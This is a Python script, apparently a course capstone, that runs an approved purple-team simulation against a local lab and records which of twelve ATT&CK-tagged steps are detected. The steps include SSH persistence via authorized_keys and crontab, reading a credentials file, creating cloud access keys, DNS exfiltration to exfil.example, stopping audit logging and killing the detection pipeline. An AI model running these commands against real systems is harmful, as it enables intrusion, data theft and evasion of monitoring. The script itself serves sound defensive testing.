#!/usr/bin/env python3
"""demo.py: SIM-2026-015, the capstone's controlled attack. Each step: what we expect (detected? prevented?), what happened (verified), and
whether a page arrived. Needs the Stage 5 lab running and pipeline.py --v2-admins writing out/pager.log. Ends with a pipeline outage on purpose."""
import datetime as dt, json, os, subprocess, sys, time, yaml
P = yaml.safe_load(open("sim-plan.yaml")); w = P["window"]; now = dt.datetime.now(dt.timezone.utc)
assert P["status"] == "approved" and dt.datetime.fromisoformat(w["start"]) <= now <= dt.datetime.fromisoformat(w["end"]), "outside the plan's window"
sh = lambda c: subprocess.run(c, shell=True, capture_output=True, text=True)
SUP = "/home/student/labs/cybersecurity_engineering/p8v9/kit/sim-013/keys/supplier"; AK = "/home/extit-adm/.ssh/authorized_keys"; TK = "AKIDLABTEST0015"
SSH = f"timeout 15 ssh -q -i {SUP} -p 2222 -b 127.0.0.66 -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null extit-adm@127.0.0.1"
import boto3, botocore
kw = dict(endpoint_url="http://127.0.0.1:4566", region_name="eu-west-2", aws_secret_access_key="lab")
setup = lambda svc: boto3.client(svc, aws_access_key_id="AKIDLABSETUP0002", **kw); atk = lambda svc: boto3.client(svc, aws_access_key_id=TK, **kw)
def prep():
    s3 = setup("s3")
    try: s3.create_bucket(Bucket="examplevet-backups", CreateBucketConfiguration={"LocationConstraint": "eu-west-2"})
    except Exception: pass
    s3.put_bucket_versioning(Bucket="examplevet-backups", VersioningConfiguration={"Status": "Enabled"})
    v = s3.put_object(Bucket="examplevet-backups", Key="exports/clients-2026-11.csv", Body=b"id,name\n1,Fictional Owner\n")["VersionId"]
    try: setup("iam").create_user(UserName="backup-job")
    except Exception: pass
    ct = setup("cloudtrail")
    try: ct.create_trail(Name="examplevet-audit", S3BucketName="examplevet-backups")
    except Exception: pass
    ct.start_logging(Name="examplevet-audit"); return v
V = prep(); sh(f"cp {AK} state/authorized_keys.before")
def s3_delete():
    try: atk("s3").delete_object(Bucket="examplevet-backups", Key="exports/clients-2026-11.csv", VersionId=V); return "version deleted"
    except botocore.exceptions.ClientError as e: return "refused: " + e.response["Error"]["Code"]
def kill_pipeline(): sh("pkill -f 'python3 pipeline.py'"); return "pipeline stopped"
def trail_delete():
    atk("cloudtrail").delete_trail(Name="examplevet-audit"); return "trail deleted"
HEX = "SIM-2026-015".encode().hex()
STEPS = [  # id, technique, what, action → returns a fact string, verify → bool, expected detection, expected prevention
 ("S1", "T1078", "supplier key login from 127.0.0.66", lambda: sh(f"{SSH} id -un").stdout.strip(), lambda r: r == "extit-adm", "DET-008", "REQ-08: refused without a second factor"),
 ("S2", "T1552.001", "read /etc/examplevet/backup.env", lambda: sh(f"{SSH} 'grep -c AWS_ /etc/examplevet/backup.env'").stdout.strip(), lambda r: r.isdigit() and int(r) > 0, None, None),
 ("S3", "T1098.004", "add a second key to authorized_keys", lambda: sh(f"{SSH} 'echo ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISIM2026015 SIM-2026-015 >> ~/.ssh/authorized_keys; wc -l < ~/.ssh/authorized_keys'").stdout.strip(), lambda r: r.isdigit(), "DET-010", None),
 ("S4", "T1053.003", "crontab persistence", lambda: sh(f"{SSH} '(crontab -l 2>/dev/null; echo \"*/30 * * * * true # SIM-2026-015\") | crontab - && crontab -l | grep -c SIM-2026-015'").stdout.strip(), lambda r: r == "1", None, None),
 ("S5", "T1005", "read 6 files on the clinical share", lambda: sh(f"{SSH} 'cat /srv/lab-share/exports/f*.txt | wc -l'").stdout.strip(), lambda r: r.isdigit() and int(r) > 0, None, None),
 ("S6", "T1098.001", "create a cloud access key for backup-job", lambda: atk("iam").create_access_key(UserName="backup-job")["AccessKey"]["UserName"], lambda r: r == "backup-job", "DET-011", None),
 ("S7", "T1530", "download the client export", lambda: str(len(atk("s3").get_object(Bucket="examplevet-backups", Key="exports/clients-2026-11.csv")["Body"].read())), lambda r: int(r) > 0, "DET-012", None),
 ("S8", "T1071.004", "3 hex-encoded DNS queries", lambda: str(sum(sh(f"dig +short +tries=1 +time=1 @127.0.0.2 {HEX[i*8:(i+1)*8]}.exfil.example").returncode == 0 for i in range(3))), lambda r: r == "3", "DET-009", None),
 ("S9", "T1685.002", "stop the cloud audit trail", lambda: (atk("cloudtrail").stop_logging(Name="examplevet-audit"), "stopped")[1], lambda r: r == "stopped", "DET-007", None),
 ("S10", "T1490", "delete a backup version", s3_delete, lambda r: r == "version deleted", "DET-013", "REQ-05: refused (object lock, C03)"),
 ("S11", "T1685", "stop the detection pipeline", kill_pipeline, lambda r: True, "DET-019 (watchdog outside the pipeline; run 1 had none)", None),
 ("S12", "T1685.002", "delete the audit trail while the pipeline is down", trail_delete, lambda r: r == "trail deleted", "DET-007 after restart", None),
]
log = []
for sid, tech, what, act, ver, det, prev in STEPS:
    t0 = dt.datetime.now(dt.timezone.utc).replace(microsecond=0)
    try: r = act()
    except Exception as e: r = f"error: {e!s:.60}"
    try: ok = ver(r)
    except Exception: ok = False
    log.append(dict(id=sid, technique=tech, what=what, at=t0.isoformat(), result=str(r), happened=ok, expect_detect=det, expect_prevent=prev))
    print(f"{t0:%H:%M:%S} {sid:3} {'done' if ok else 'DID NOT HAPPEN'}: {what} → {r}", flush=True); time.sleep(3)
json.dump(log, open("out/steps.json", "w"), indent=1)
